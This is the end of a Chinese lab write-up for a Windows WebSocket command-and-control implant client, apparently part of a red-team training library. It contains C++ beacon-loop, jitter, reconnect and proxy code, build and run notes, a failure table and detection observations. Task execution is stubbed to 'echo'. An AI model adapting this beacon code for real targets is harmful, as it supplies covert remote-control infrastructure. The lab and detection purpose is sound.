            // 至少完成一轮 beacon + 窗口，才把该连接视为“有效轮次”
            round_ok = true;
            if (cfg.max_beacons > 0 && beacons_done >= cfg.max_beacons) {
                out.kind = EndKind::MaxBeacons;
                out.msg = "max beacons reached";
                break;
            }
            if (g_stop) {
                out.kind = EndKind::Stop;
                out.msg = "stopped by console signal";
                break;
            }
            // ---- 休眠到下一轮：间隔 = <BEACON_INTERVAL> ×（1 ± <JITTER>/100）秒，扣掉本轮已耗时 ----
            const long long interval_ms = static_cast<long long>(cfg.beacon_interval) * 1000LL;
            const long long low = interval_ms * (100 - cfg.jitter) / 100;
            const long long high = interval_ms * (100 + cfg.jitter) / 100;
            const long long target = low + static_cast<long long>(random_u64() % static_cast<unsigned long long>(high - low + 1));
            const long long elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(now_steady() - round_start).count();
            long long sleep_ms = target - elapsed + static_cast<long long>(extra_sleep_ms);
            extra_sleep_ms = 0;
            if (sleep_ms < 0) sleep_ms = 0;
            log_event("DEBUG", "beacon.sleep", 0, "sleep until next beacon", "", cfg.session_id, "", -1, sleep_ms);
            const auto wake = now_steady() + std::chrono::milliseconds(sleep_ms);
            while (!g_stop && now_steady() < wake) {
                const long long left = std::chrono::duration_cast<std::chrono::milliseconds>(wake - now_steady()).count();
                if (left <= 0) break;
                Sleep(static_cast<DWORD>(std::min<long long>(left, 100)));
            }
        }
        // 连接结束时二进制消息流里还留有半帧：按 D03 第 2.2 节丢弃半帧缓冲并记 E_NET
        if (!bin_buf.empty()) {
            log_event("WARN", "frame.truncated", 2, "discard incomplete binary frame buffer on connection end", "E_NET",
                      cfg.session_id, "", static_cast<long long>(bin_buf.size()));
            bin_buf.clear();
        }
    } while (false);

    // 收尾：若连接以对端 Close 或错误结束，但未经过 classify_end（例如退出循环后），补记一次
    if (out.kind == EndKind::None) {
        if (stop_conn) {
            out.kind = is_fatal ? EndKind::Fatal : EndKind::Reconnect;
            out.exit_code = end_exit;
            out.code = end_code;
            out.msg = end_msg;
        } else {
            out.kind = EndKind::Reconnect;
            out.exit_code = 2;
            out.code = "E_NET";
            out.msg = "connection closed";
        }
    }
    out.round_ok = round_ok;
    cleanup();
}

// 重连退避：1s, 2s, 4s, 8s, 16s, 32s（上限 60s）+ 0–250ms 抖动；分片休眠以响应 Ctrl+C。
void backoff_sleep(int failures) {
    const int shift = std::min(std::max(failures - 1, 0), 6);
    unsigned long long base = static_cast<unsigned long long>(kBackoffBaseMs) << shift;
    if (base > static_cast<unsigned long long>(kBackoffCapMs)) base = static_cast<unsigned long long>(kBackoffCapMs);
    base += random_u32() % 251;
    log_event("INFO", "reconnect.backoff", 2, "reconnect backoff " + std::to_string(base) + " ms", "", "");
    const auto wake = now_steady() + std::chrono::milliseconds(static_cast<long long>(base));
    while (!g_stop && now_steady() < wake) {
        const long long left = std::chrono::duration_cast<std::chrono::milliseconds>(wake - now_steady()).count();
        if (left <= 0) break;
        Sleep(static_cast<DWORD>(std::min<long long>(left, 100)));
    }
}

// ---------------------------------------------------------------------------
// 十、会话与代理配置：WinHttpOpen + WinHttpSetOption(WINHTTP_OPTION_PROXY) + 超时
// ---------------------------------------------------------------------------
HINTERNET open_session(const Config& cfg, std::wstring& proxy_w_keepalive) {
    HINTERNET h = nullptr;
    if (cfg.no_proxy) {
        // 直连模式（--no-proxy，自检用）：不读取注册表代理与 PAC
        h = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!h) fatal(2, "E_NET", "WinHttpOpen(NO_PROXY) failed: " + winhttp_err(GetLastError()));
        log_event("INFO", "proxy.mode", 0, "proxy mode: direct (NO_PROXY)", "", cfg.session_id);
    } else {
        // 默认：WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY（Windows 8.1+，系统/用户代理设置与 PAC）
        h = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!h) {
            const DWORD first_err = GetLastError();
            // Windows 8 不支持 AUTOMATIC_PROXY：退回 DEFAULT_PROXY（注册表静态代理/直连，不含 PAC）
            h = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
            if (!h) fatal(2, "E_NET", "WinHttpOpen failed: " + winhttp_err(GetLastError()));
            log_event("WARN", "proxy.mode", 0,
                      "AUTOMATIC_PROXY unavailable (" + winhttp_err(first_err) + "); fallback to DEFAULT_PROXY", "", cfg.session_id);
        } else {
            log_event("INFO", "proxy.mode", 0, "proxy mode: system proxy (AUTOMATIC_PROXY)", "", cfg.session_id);
        }
        if (cfg.explicit_proxy) {
            // 显式代理覆盖系统代理：WINHTTP_OPTION_PROXY + WINHTTP_PROXY_INFO（NAMED_PROXY）
            proxy_w_keepalive = cfg.proxy_w;
            WINHTTP_PROXY_INFO pi;
            std::memset(&pi, 0, sizeof(pi));
            pi.dwAccessType = WINHTTP_ACCESS_TYPE_NAMED_PROXY;
            pi.lpszProxy = &proxy_w_keepalive[0];
            pi.lpszProxyBypass = nullptr;
            if (!WinHttpSetOption(h, WINHTTP_OPTION_PROXY, &pi, sizeof(pi))) {
                const DWORD e = GetLastError();
                WinHttpCloseHandle(h);
                fatal(1, "E_ARG", "WinHttpSetOption(WINHTTP_OPTION_PROXY) failed: " + winhttp_err(e));
            }
            log_event("INFO", "proxy.configured", 0, "explicit HTTP proxy set via WINHTTP_OPTION_PROXY: " + cfg.proxy_display, "",
                      cfg.session_id);
        }
    }
    // HTTP 事务超时（名称解析/建连/发送/握手响应）；WebSocket 建立后的等待由接收线程 + 本地截止时间控制
    if (!WinHttpSetTimeouts(h, kResolveTimeoutMs, kConnectTimeoutMs, kSendTimeoutMs, kReceiveTimeoutMs)) {
        const DWORD e = GetLastError();
        WinHttpCloseHandle(h);
        fatal(2, "E_NET", "WinHttpSetTimeouts failed: " + winhttp_err(e));
    }
    return h;
}

int run_loop(HINTERNET hSession, Config& cfg) {
    std::atomic<uint32_t> rx_limit(cfg.max_frame);
    int failures = 0;
    int beacons_done = 0;
    for (;;) {
        if (g_stop) {
            log_event("INFO", "ws.stop", 0, "stopped by console signal", "", cfg.session_id);
            return 0;
        }
        if (cfg.max_beacons > 0 && beacons_done >= cfg.max_beacons) {
            log_event("INFO", "ws.stop", 0, "max beacons reached", "", cfg.session_id);
            return 0;
        }
        ConnOutcome out;
        run_connection(hSession, cfg, beacons_done, rx_limit, out);
        if (out.kind == EndKind::Fatal) {
            log_event("ERROR", "ws.fatal", out.exit_code, out.msg, out.code, cfg.session_id);
            return out.exit_code;
        }
        if (out.kind == EndKind::Stop) {
            log_event("INFO", "ws.stop", 0, out.msg, "", cfg.session_id);
            return 0;
        }
        if (out.kind == EndKind::MaxBeacons) {
            log_event("INFO", "ws.stop", 0, out.msg, "", cfg.session_id);
            return 0;
        }
        // 重连：只有完成过一轮的连接才清零连续失败计数，避免“连上即断”无限重试
        if (out.round_ok) failures = 0;
        failures += 1;
        if (failures > kMaxConsecutiveFailures) {
            const int ec = (out.exit_code >= 1 && out.exit_code <= 4) ? out.exit_code : 2;
            log_event("ERROR", "ws.fatal", ec,
                      "connection failed " + std::to_string(failures) + " times in a row; giving up", out.code, cfg.session_id);
            return ec;
        }
        backoff_sleep(failures);
    }
}

}  // namespace

int main() {
    SetConsoleCtrlHandler(ctrl_handler, TRUE);
    try {
        bool help = false;
        Config cfg = load_config(help);
        if (help) {
            print_usage();
            return 0;
        }
        g_remote = (cfg.c2_host.find(':') != std::string::npos ? "[" + cfg.c2_host + "]" : cfg.c2_host) + ":" +
                   std::to_string(cfg.c2_port);
        log_event("INFO", "config.loaded", 0,
                  "config loaded: host=" + cfg.c2_host + " port=" + std::to_string(cfg.c2_port) + " uri=" + cfg.uri +
                      " ws_path=" + cfg.ws_path + " frame_encoding=" + cfg.frame_encoding + " auth_mode=" + cfg.auth_mode +
                      " interval=" + std::to_string(cfg.beacon_interval) + " jitter=" + std::to_string(cfg.jitter) +
                      " max_frame=" + std::to_string(cfg.max_frame) +
                      " proxy=" + (cfg.no_proxy ? std::string("direct") : (cfg.explicit_proxy ? cfg.proxy_display : std::string("system"))) +
                      " token=***",
                  "", cfg.session_id);
        std::wstring proxy_w_keepalive;
        HINTERNET hSession = open_session(cfg, proxy_w_keepalive);
        const int rc = run_loop(hSession, cfg);
        WinHttpCloseHandle(hSession);
        return rc;
    } catch (const Fatal& f) {
        log_event("ERROR", "fatal", f.exit_code, f.msg, f.code);
        return f.exit_code;
    } catch (const std::exception& e) {
        log_event("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL");
        return 2;
    }
}
```

条件：仅在已授权隔离靶场或本地回环环境对自研 D04 服务端运行；运行前设置 `CSKF_AUTH_TOKEN`（或 `--auth-mode first-frame` 由首帧 register 携带令牌），不把令牌写入源码或提交记录；自签测试证书必须先让测试机信任，程序本身不跳过证书校验。
检测/噪声：产生一次 HTTP/1.1 `GET <URI>/ws` 升级握手（带 `Upgrade: websocket` 与 `Sec-WebSocket-Key`）、随后一条到 `<C2_HOST>:<C2_PORT>` 的 TLS 长连接、按 `interval ± jitter` 周期的 `beacon` 消息与 30 秒协议保活、断开后的退避重连，以及 `stderr` 上的高频 JSON 日志；检测观测见「对应检测观测」，库内规则需按环境白名单核对误报。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /DUNICODE /D_UNICODE /DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\" /DCSKF_C2_PORT_DEFAULT=8443 WebSocketC2.cpp winhttp.lib shell32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；源码内也有 `#pragma comment(lib, "winhttp.lib")` 与 `shell32.lib`，输出 `WebSocketC2.exe`，编译产物不提交）。

静态检查与验证说明：本机 PATH 中没有 MSVC `cl`，**未用 `cl` 编译**；改用 MinGW-w64 `g++ 16.1.0` 以 `-std=c++17 -Wall -Wextra -fsyntax-only` 做语法检查通过（仅有两条 `#pragma comment` 的 `unknown pragmas` 警告），再以 `g++ -std=c++17 -O0 -o WebSocketC2.exe WebSocketC2.cpp -lwinhttp -lshell32` 链接通过（退出 0）。编译产物只做不联网的参数、配置与回环连接分支自检：`--help` 退出 0；`--bogus` 退出 1（`E_ARG`）；不设 `CSKF_AUTH_TOKEN` 退出 1（`E_ARG`）；`--proxy-url socks5://127.0.0.1:1080` 退出 1（`E_ARG`）；`--max-frame 100` 退出 1（`E_ARG`）；`--frame-encoding bogus` 退出 1（`E_ARG`）；配置里 `c2_port` 写成字符串退出 3（`E_VERIFY`）；配置含重复键退出 3（`E_JSON`）；`--no-proxy --c2-port 1` 对回环未监听端口运行，日志依次出现 `config.loaded`、`proxy.mode`、`handshake.fail`（`12029 ERROR_WINHTTP_CANNOT_CONNECT`）与 `reconnect.backoff`，退避至 6 次失败后以 `ws.fatal` 退出 2，并核对输出为合法 JSON Lines。**未在隔离靶场对按 D04 实现的 WebSocket 服务端做端到端实测，也未连接任何公网或真实目标**，证据状态为「文档核对」；临时文件已删除，未入库。

隔离靶场运行示例（Bash；先把 `<...>` 换成本机靶场值，令牌只在当前 shell 会话临时设置）：`export CSKF_AUTH_TOKEN="$(openssl rand -hex 16)"`（服务端同步配置同一令牌）后执行 `./WebSocketC2.exe --max-beacons 2 --recv-wait-ms 2000 2>ws.jsonl`；服务端队列为空时预期日志出现 `config.loaded`、`proxy.mode`、`handshake.ok`（`path=/api/v1/ws`）、`register.sent`、`register.ok`、`beacon.sent`、`beacon.sleep`，第二轮 `beacon.sent` 后达到 `--max-beacons 2` 记 `ws.stop` 并退出 0。用 D04 的 `POST <URI>/operator/tasks` 入队 `echo` 任务后，下一轮等待窗口内应出现 `task.handled` 与 `result.ok`（`task_state=completed`）。首帧鉴权可改用 `--auth-mode first-frame`（不设 `Authorization` 头，令牌在 register JSON 的 `token` 字段里）；强制直连加 `--no-proxy`，走显式代理加 `--proxy-url http://127.0.0.1:8080`（换成靶场代理）。自检只使用回环 `127.0.0.1` 与自签测试 CA；`openssl` 仅用于生成测试令牌，不写进任何文件。

## 预期行为与失败分支

正常链路：加载配置（`config.loaded`，令牌固定写 `token=***`）→ `WinHttpOpen`、`WinHttpSetTimeouts`、`WinHttpConnect` → 升级请求返回 `101` → `WinHttpWebSocketCompleteUpgrade` 成功（`handshake.ok`）→ 发 register 文本帧（`register.sent`）→ 收到 register 响应并采用服务端回显参数（`register.ok`）→ 每轮 `WinHttpWebSocketSend` 发 `beacon` 信封（`beacon.sent`）→ 等待窗口内无任务则出现 `beacon.sleep`，有任务则 `task.handled` 并回 `result`，收到 `ack` 记 `result.ok` → 按 `interval ×（1 ± jitter/100）` 休眠 → 下一轮 `beacon`。`rc≠0` 的结果仍以 `result` 回执，服务端把它记为 `failed`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 未知命令行参数、缺值、`--max-beacons`/`--recv-wait-ms` 非数字或越界、`--auth-mode` 非 `header`/`first-frame`、`--frame-encoding` 非 `json`/`length-prefix` | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 立即退出 | 1 | `E_ARG` |
| 配置文件超过 1 MiB、带 BOM、非 UTF-8、JSON 畸形、重复键、顶层非对象 | 立即退出 | 3 | `E_JSON` |
| JSON 字段类型不符（如 `c2_port` 写成字符串）、`CSKF_*` 数字环境变量解析失败 | 立即退出 | 3 | `E_VERIFY` |
| 缺 `auth_token`、令牌长度/字符集非法、`c2_host`/`uri`/`session_id`/数值越界、`proxy_url` 非 `http://host[:port]`（含 `socks5://`、`https://`、`user:pass@`） | 立即退出 | 1 | `E_ARG` |
| `WinHttpOpen` 失败（含 `NO_PROXY` 或回退 `DEFAULT_PROXY` 后仍失败）或 `WinHttpSetTimeouts` 失败 | 立即退出 | 2 | `E_NET`（`fatal`） |
| `WinHttpSetOption(WINHTTP_OPTION_PROXY)` 失败 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 握手 `WinHttpSendRequest`/`WinHttpReceiveResponse` 返回 `ERROR_WINHTTP_TIMEOUT`（12002，`WinHttpSetTimeouts` 的 5s/5s/10s/15s 触发） | 退避重连；连续 6 次失败退出 | 2（达上限时） | `E_TIMEOUT`（`handshake.fail`） |
| DNS 解析失败 12007、连接被拒 12029、连接重置/建连失败 12030、其它 `SendRequest`/`ReceiveResponse` 错误 | 同上传避重连；连续 6 次失败退出 | 2（达上限时） | `E_NET`（`handshake.fail`） |
| TLS 证书不受信任或主机名不匹配（12175 `ERROR_WINHTTP_SECURE_FAILURE`，出现在 `SendRequest`/`ReceiveResponse`/`CompleteUpgrade`） | 不重试，立即退出 | 3 | `E_VERIFY`（`handshake.fail`） |
| 代理需要认证：`SendRequest`/`ReceiveResponse` 返回 12015 `ERROR_WINHTTP_LOGIN_FAILURE`，或握手响应 HTTP `407` | 不重试，立即退出 | 4 | `E_PERM`（`handshake.fail` / `handshake.rejected`） |
| 握手响应 HTTP `401`（可带 `error` 信封 `E_AUTH`/`E_PERM`） | 不重试，立即退出 | 4 | `E_AUTH`（信封写 `E_PERM` 时记 `E_PERM`，`handshake.rejected`） |
| 握手响应 HTTP `403` | 不重试，立即退出 | 4 | `E_PERM`（`handshake.rejected`） |
| 握手响应 HTTP `404` | 不重试，立即退出 | 1 | `E_NOT_FOUND`（`handshake.rejected`） |
| 握手响应 HTTP `429` | 退避重连；连续 6 次失败退出 | 2（达上限时） | `E_RATE_LIMIT`（`handshake.rejected`） |
| 握手响应 HTTP `5xx` | 退避重连；连续 6 次失败退出 | 2（达上限时） | `E_INTERNAL`（有 `error` 信封时用其短码，`handshake.rejected`） |
| 握手响应其它状态（如 `200`、`400`、`426` 等非 101） | 不升级，读完错误体后退出 | 3（有 `error` 信封按信封分类） | 无信封时 `E_VERIFY`（`handshake.rejected`） |
| 状态码 `101` 但 `WinHttpWebSocketCompleteUpgrade` 失败 | 12175 不重试立即退出；其它（含 12002）退避重连 | 3（12175）/ 2（重连，6 次后） | `E_VERIFY` / `E_NET`（`handshake.fail`） |
| `WinHttpAddRequestHeaders(Authorization)` 失败 | 立即退出 | 1 | `E_ARG`（`handshake.fail`） |
| 首帧 register 发送失败（`WinHttpWebSocketSend` 返回非 0） | 退避重连 | —（重连；6 次后退出 2） | `E_NET` 或 `E_TIMEOUT`（`register.send_fail`） |
| register 10 秒内无响应（`--recv-wait-ms` 不影响该超时） | 退避重连 | —（重连；6 次后退出 2） | `E_TIMEOUT`（`register.timeout`） |
| register 阶段收到 `error` 信封且 `rc=4`（令牌无效/权限不足） | 不重试，立即退出 | 4 | 信封短码（`E_AUTH`/`E_PERM`，`register.rejected`） |
| register 阶段收到其它 `error` 信封（`rc≠4`） | 退避重连 | —（重连） | 信封短码（`register.rejected`） |
| register 响应不是合法 JSON（记 `register.bad_json` 后继续等）或注册阶段收到二进制消息（记 `register.unexpected` 后忽略） | 继续等到 10 秒超时 | — | `E_JSON`（JSON 非法）；`register.unexpected` 为 WARN |
| register 响应字段缺失/非法（`v`≠1、`sid` 非 16 位小写十六进制、`interval`/`jitter`/`max_frame`/`server_ts`/`lease_seconds` 缺失或越界） | 不重试，立即退出 | 3 | `E_VERIFY`（`register.invalid`） |
| 收到对端 Close `1000`（正常关闭） | 记 `close.received`，回 Close 后按重连处理（不把 1000 当退出条件） | —（重连；6 次后退出 2） | `E_OK`（`close.received`） |
| 对端 Close `1001`、`1005`、`1006` 或未知关闭码 | 回 Close 后重连 | —（重连） | `E_NET`（`close.received`） |
| 对端 Close `1002`（协议错误，如服务端收到未掩码帧/RSV 或 opcode 非法/长度前缀非法） | 回 Close 后重连 | —（重连） | `E_FRAME`（`close.received`） |
| 对端 Close `1003` | 回 Close 后重连 | —（重连） | `E_TYPE`（`close.received`） |
| 对端 Close `1007`（文本帧非法 UTF-8） | 回 Close 后重连 | —（重连） | `E_JSON`（`close.received`） |
| 对端 Close `1008`（首帧 register 失败/令牌无效/权限不足） | 不重试，立即退出 | 4 | `E_AUTH`（`close.received`、`ws.fatal`） |
| 对端 Close `1009`（消息过大） | 回 Close 后重连 | —（重连） | `E_FRAME`（`close.received`） |
| 对端 Close `1011`（服务端内部错误） | 回 Close 后重连 | —（重连） | `E_INTERNAL`（`close.received`） |
| 对端 Close `1015`（TLS 握手失败，仅本端观察值，不会在线上出现） | 回 Close 后重连 | —（重连） | `E_VERIFY`（`close.received`） |
| 接收线程 `WinHttpWebSocketReceive` 返回 `ERROR_WINHTTP_OPERATION_CANCELLED`（12017，本地 Close 取消挂起调用，属预期路径） | 重连 | —（重连） | `E_NET`（不记 `ws.recv_fail`，随后 `reconnect.backoff`） |
| `WinHttpWebSocketReceive` 返回 `ERROR_WINHTTP_TIMEOUT`（12002）或 `ERROR_WINHTTP_CONNECTION_ERROR` 等连接重置错误 | 重连 | —（重连） | `E_TIMEOUT` / `E_NET`（`ws.recv_fail`） |
| `WinHttpWebSocketReceive` 返回 `ERROR_WINHTTP_INVALID_SERVER_RESPONSE`（12152，帧/协议解析失败） | 重连 | —（重连；6 次后按分类退出 3） | `E_FRAME`（`ws.recv_fail`） |
| `WinHttpWebSocketReceive` 返回 `ERROR_WINHTTP_SECURE_FAILURE`（12175） | 重连 | —（重连；6 次后按分类退出 3） | `E_VERIFY`（`ws.recv_fail`） |
| 单条消息超过上限（文本 > `<MAX_FRAME>`，二进制含 4 字节前缀 > `<MAX_FRAME>`+4），或同一消息内文本/二进制分片类型混杂 | 接收线程调 `WinHttpWebSocketClose` 以 `1009`（混杂为 `1002`）主动关闭，主线程重连 | —（重连） | `E_FRAME`（`close.sent`） |
| 二进制消息长度前缀 `N=0` | 记 `frame.invalid`，以 `1002` 主动关闭后重连 | —（重连；6 次后按分类退出 3） | `E_FRAME` |
| 二进制消息长度前缀 `N > <MAX_FRAME>` | 记 `frame.invalid`，以 `1009` 主动关闭后重连 | —（重连；6 次后按分类退出 3） | `E_FRAME` |
| 连接结束时二进制流里还有半帧 | 丢弃缓冲并告警，随重连重新开始 | — | `E_NET`（`frame.truncated`，WARN） |
| 收到非法信封（JSON 畸形、`v`≠1、未知 `type`、`sid`/`tid`/`seq`/`total`/`enc`/`ts` 缺失或越界、`rc` 与 `err` 分类不符等） | 记 `envelope.invalid` 丢弃本条，连接继续 | — | 对应短码（WARN，`rc` 1 或 3） |
| 信封 `sid` 与本会话不符 | 记 `envelope.foreign_sid` 丢弃本条，连接继续 | — | `E_AUTH`（WARN） |
| `task` 的 `data` 不是对象、`enc=b64` 非法 Base64、载荷不是 JSON 对象，或 `command`/`args`/`timeout_s` 非法 | 记 `task.invalid`，回 `error` 信封 `E_ARG`（`rc=1`），连接继续 | — | `E_ARG` |
| 同一 `tid` 的任务重复到达且已完成 | 记 `task.duplicate`，重发已存 `result`，不重复执行（结果缓存最多 256 条） | — | `rc=0`（INFO） |
| `task` 分片：`total` 2–1024、`enc` 为 `utf8`/`b64` | 按 `(sid, tid)` 重组并在收齐后交给 echo 骨架 | — | 收齐后 `task.handled` |
| 任务分片超时（120 秒）、重组载荷超过 64 MiB、分片头字段冲突、重复 `seq` 载荷不同、分片 Base64 非法 | 丢弃该重组缓冲，回 `error` 信封（`E_TIMEOUT`/`E_FRAG`/`E_VERIFY`），连接继续 | — | `reasm.timeout`/`reasm.overflow`/`reasm.conflict`/`reasm.b64`（WARN） |
| 发送 `beacon`/`result`/`error` 失败（`WinHttpWebSocketSend` 返回非 0） | 记 `beacon.send_fail` 或 `ws.send_fail`，重连 | —（重连） | `E_TIMEOUT` 或 `E_NET`（WARN） |
| 出站信封超过 `<MAX_FRAME>`（本卡不做结果分片） | 记 `frame.too_large`，不重试，立即退出 | 3 | `E_FRAME` |
| 收到 `ack` 且 `data.received=true` | 记 `result.ok`（`task_state=completed` 或 `failed`），连接继续 | — | `rc=0` |
| 收到 `ack` 但只有 `received_chunks`（未收齐，202 风格）或两者都缺 | 分别记 `result.partial`（INFO）或 `ack.invalid`（WARN），连接继续 | — | — |
| 收到 `error` 信封 `E_AUTH`/`E_PERM` | 记 `server.error`，不重试，立即退出 | 4 | `E_AUTH`/`E_PERM` |
| 收到 `error` 信封 `E_RATE_LIMIT` | 记 `server.error`，下一次 beacon 前额外等待一个 `<BEACON_INTERVAL>`，连接继续 | — | `E_RATE_LIMIT`（WARN） |
| 收到其它 `error` 信封（`E_ARG`/`E_NOT_FOUND`/`E_FRAG` 等） | 记 `server.error`，连接继续 | — | 信封短码（`rc≥3` 为 ERROR，否则 WARN） |
| 收到本端不应处理的 `beacon`/`result` 等类型 | 记 `envelope.unexpected`（DEBUG）忽略，连接继续 | — | — |
| 控制台 Ctrl+C / Ctrl+Break | 停止标志在 ≤100 ms 分片内生效，发 Close(1000)、回收线程与句柄后退出 | 0 | `ws.stop` |
| 达到 `--max-beacons N` | 完成第 N 轮 beacon 与等待窗口后发 Close(1000) 退出 | 0 | `ws.stop` |
| 连续 6 次连接失败（前 5 次失败后按 1/2/4/8/16 s + 抖动退避，完成过一轮的连接才清零计数） | 不再重试，退出 | 取最后一次分类（1–4，无法分类为 2） | `ws.fatal` + 最后一次短码 |

保留的差异与边界（按 D03 第 8.3 节写明，不自行新增字段）：

- 任务处理是骨架：只有 `echo` 有实际输出，其他命令返回 `rc=1`、`err=E_ARG` 并由服务端记为 `failed`；不执行任何系统命令，不调用 `CreateProcess`。
- 本卡只处理单分片 `result`（`seq=0`、`total=1`、`enc=utf8`），超过 `<MAX_FRAME>` 直接退出 3，不做结果分片与降片；接收侧支持 `task` 的 `utf8`/`b64` 分片重组，多分片结果发送、分片降级与 `202` 式部分接收留给 R-C2X-52、R-C2X-131 等卡。
- WebSocket 没有 HTTP 状态码，`204` 语义不适用：服务端在等待期内无任务时不发送任何帧，客户端以本轮等待窗口（默认 2 秒）本地计时判定本轮空，记 `beacon.sleep` 而不记错误；晚到的任务留在接收队列，在下一轮窗口处理。`beacon` 的 `data.wait` 字段本卡不发送（固定 `status="idle"`、`load=0`，有历史结果时附 `last_rc`）。
- 握手头（`Upgrade`/`Connection`/`Sec-WebSocket-Key`/`Sec-WebSocket-Version`）由 WinHTTP 栈自动补齐并校验 `Sec-WebSocket-Accept`，本卡不手工拼写；`Sec-WebSocket-Protocol`、`Sec-WebSocket-Extensions`、`Origin` 不发送。升级请求固定 HTTP/1.1，不涉及 HTTP/2 Extended CONNECT。
- Ping/Pong 由 WinHTTP 栈内部处理，本卡不手工调用 `WinHttpWebSocketSend` 发送 Ping/Pong，也不处理 `WinHttpWebSocketShutdown` 半关闭；心跳只靠 `WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL`（30 秒）与应用层 `beacon`。
- 对端 Close `1000` 按重连处理而不是退出：程序只在 Ctrl+C、`--max-beacons` 达到或致命错误时结束；若靶场服务端主动正常关闭连接，程序会退避后重新握手，这是测试时容易观察到的现象。
- 同步 `WinHttpWebSocketReceive` 阻塞在独立接收线程里，主线程不直接调用 Receive；升级后的等待窗口不是通过 `WinHttpSetTimeouts` 实现，而是主线程本地截止时间（`--recv-wait-ms`，100–60000 ms，默认 2000）。
- 代理只支持显式 `http://host[:port]` 或系统代理/PAC，不支持 SOCKS（WinHTTP 无 SOCKS 支持）、`https://` 代理 URL 与代理认证（`user:pass@` 及 407 凭据输入）；需要认证的代理直接按 `E_PERM` 退出 4。
- `<PROXY_URL>` 默认空串（跟随系统代理）、`<FRAME_ENCODING>` 默认 `json`，与 D02 表默认值的差异见上节。
- `<AUTH_TOKEN>` 只从环境变量或配置文件读取，不接受命令行参数（进程列表可见）；不提供 `<INSECURE>`、`<TLS_CA>`、`<TLS_PIN_SHA256>` 等开关，证书校验固定用系统信任库；`--auth-mode`、`--max-beacons`、`--recv-wait-ms`、`--no-proxy` 是本卡自定义的自检选项，不是 D02 占位符。
- `implant_id` 由主机名与用户名经 FNV-1a 派生为 `imp-<16 位十六进制>`，同一靶机重启复用同一 `implant_id`（D04 第 3.3 节），不是 CSPRNG 标识；仅适用于隔离靶场。register 与 `Sec-WebSocket-Key` 的随机数由 WinHTTP 栈的 CSPRNG 生成。
- 首次 register 之前日志里的 `session_id` 取自 `<SESSION_ID>` 配置值；register 成功后所有信封与日志改用服务端签发的 `sid`（`a1b2c3d4e5f60718` 只是默认示例值）。
- 本卡日志固定输出到 `stderr`，不读 `log_file`/`log_level`（不在本卡占位符列表内）；程序不写任何磁盘文件，只读配置文件。

## 对应检测观测

以下为写卡时按官方文档与库内检测资料整理的观测点；本卡未在真实网络或 EDR 下采集，具体事件字段与命中条件需在隔离靶场按 D15/D16 核对后回填。

- 握手侧（网关/反向代理访问日志、TLS 终结或明文实验抓包）：`GET <URI>/ws`（HTTP/1.1）、`Upgrade: websocket`、`Connection` 含 `Upgrade`、`Sec-WebSocket-Version: 13`、`Sec-WebSocket-Key`、`Host: <C2_HOST>:<C2_PORT>`、响应 `101`；不发送 `Origin`/`Sec-WebSocket-Protocol`/`Sec-WebSocket-Extensions`。`User-Agent` 固定为 `CSKF-Lab-WebSocket/1.0`（来自 `WinHttpOpen`，只出现在握手请求里，升级后帧不再带 HTTP 头；在 TLS 被中间终止或明文实验时才可见，不应把“看到该 UA”当作唯一判据）。header 模式下 `Authorization: Bearer` 只在握手请求头里出现一次，日志与抓包归档不得保留令牌。字段判据与误报治理见 [WebSocket 连接与消息：检测映射](../../../../Web安全/WebSocket连接与消息/检测映射.md) 第 1、2、4 节。
- 长连接与心跳周期：`101` 后 TCP 连接保持；应用层 `beacon` 按 `interval ± jitter%` 到达（默认 60 s ± 20%，即 48–72 秒，带随机抖动），协议层由 WinHTTP 栈按 30 秒间隔发送保活；空闲代理或防火墙超时切断后按 1–16 秒退避重连，握手日志重复出现。典型节律是“一次 101 握手 → 一条长连接 → 周期 beacon → 断开 → 退避 → 再握手”，与 HTTP 轮询卡“每轮新建请求”的周期不同。
- 代理、DNS 与 TLS：`AUTOMATIC_PROXY` 下若测试机配置了系统代理，或显式 `--proxy-url http://127.0.0.1:8080` 时，代理日志会出现到 `<C2_HOST>:<C2_PORT>` 的 CONNECT 隧道记录（`CONNECT <C2_HOST>:<C2_PORT> HTTP/1.1` 后为 TLS 密文）与长连接存活时长，被拒时出现一次 407 且进程随后退出 4；出口 DNS 日志出现 `<C2_HOST>` 的解析（首次连接、重连或 TTL 过期）。`wss://` 的 TLS 观测为 SNI=`<C2_HOST>`（域名为宿主时）、证书链（自签测试 CA 不是公共受信 CA）、ALPN 协商结果与客户端 JA3/JA4 指纹；JA3/JA4 由操作系统 Schannel 与系统版本决定，本卡不设置 TLS 扩展与密码套件，不能据此固定指纹。
- 服务端与协议侧（按 D04 日志/审计）：`/ws` 的 101 握手、register 成功或失败（401 + `error` 信封，或 error 信封 + `1008` 关闭）、按 `sid` 的长连接与 beacon 节奏、`ack`/`error` 信封，以及关闭码 `1000`（任一方主动 Close）、`1002`（协议错误，含未掩码客户端帧、RSV/opcode/长度前缀非法）、`1007`（文本帧非法 UTF-8）、`1008`（首帧 register 失败/令牌无效/权限不足）、`1009`（单条消息超过 `<MAX_FRAME>`）、`1011`（服务端内部错误）的记录。本卡本地主动关闭会产生 `1002`（`N=0` 或分片类型混杂）或 `1009`（超限），对应日志 `frame.invalid`/`close.sent`。
